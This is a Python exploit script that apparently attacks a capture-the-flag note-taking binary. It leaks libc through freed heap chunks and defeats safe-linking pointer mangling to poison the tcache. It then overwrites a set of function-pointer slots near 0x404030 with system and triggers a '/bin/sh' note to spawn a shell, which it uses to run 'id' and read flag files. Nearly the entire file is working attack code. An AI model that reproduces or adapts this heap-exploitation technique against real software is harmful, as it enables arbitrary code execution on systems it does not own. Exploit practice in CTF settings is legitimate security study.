#!/usr/bin/env python3
"""Test overwriting the function slot at 0x404030 and other candidate slots."""
import sys, time
sys.path.insert(0,'.')
from exp_framework import Conn, p64, u64

SZ = 32
STD_OFF = 0x2355c0
SYS_OFF = 0x5c4c0

def content(r):
    i = r.find(b'Content: ')
    if i < 0: return b''
    j = r.find(b'\n\n1. Add note', i)
    if j < 0: j = r.find(b'\n1. Add note', i)
    return r[i+9:j] if j > 0 else r[i+9:]

def test_slot(slot_addr, value, trigger_idx=2):
    c = Conn()
    # leak libc
    c.add(0, SZ, b'A'*SZ); c.add(1, SZ, b'B'*SZ); c.delete(0); c.delete(1)
    d0 = content(c.show(0)); d1 = content(c.show(1))
    m0 = u64(d0); key = u64(d0, 8); m1 = u64(d1)
    c0 = m1 ^ m0; c1 = c0 + 0x20
    hi = m0 if (c1 >> 12) == m0 else m0 + 1
    c.edit(1, p64(hi ^ 0x404070) + p64(key))
    c.add(2, SZ, b'Z'*SZ); c.add(3, SZ, b'\x00'*8)
    P = u64(content(c.show(3)), 16)
    base = P - STD_OFF
    system = base + SYS_OFF
    print(f'[*] slot={slot_addr:#x} base={base:#x} system={system:#x}')
    # reuse 0,1 for poison to slot
    c.add(0, SZ, b'C'*SZ); c.add(1, SZ, b'D'*SZ); c.delete(0); c.delete(1)
    e0 = content(c.show(0)); e1 = content(c.show(1))
    n0 = u64(e0); k2 = u64(e0, 8); n1 = u64(e1)
    d0b = n1 ^ n0; d1b = d0b + 0x20
    hi2 = n0 if (d1b >> 12) == n0 else n0 + 1
    val = system if value == 'system' else value
    c.edit(1, p64(hi2 ^ slot_addr) + p64(k2))
    c.add(4, SZ, b'/bin/sh\x00' + b'E'*24)
    r = c.add(5, SZ, p64(val)+p64(0))
    print(f'[*] write resp: {r[:60]!r}')
    # trigger delete on note 4
    c.send(b'4\n'); c.expect(b'Index: '); c.send(b'4\n')
    c.s.settimeout(2)
    try: out = c.s.recv(65536)
    except: out = b''
    print(f'[*] delete resp: {out[:200]!r}')
    c.send(b'echo PWNED_MARKER; id; cat flag.txt /flag /flag.txt 2>/dev/null\n')
    c.s.settimeout(2)
    try: out2 = c.s.recv(65536)
    except: out2 = b''
    print(f'[*] shell resp: {out2[:300]!r}')
    c.s.close()
    return out, out2

if __name__ == '__main__':
    for slot in [0x404030, 0x404018, 0x404020, 0x404028, 0x404038, 0x404040, 0x404048, 0x404050, 0x404058, 0x404060, 0x404068]:
        test_slot(slot, 'system')
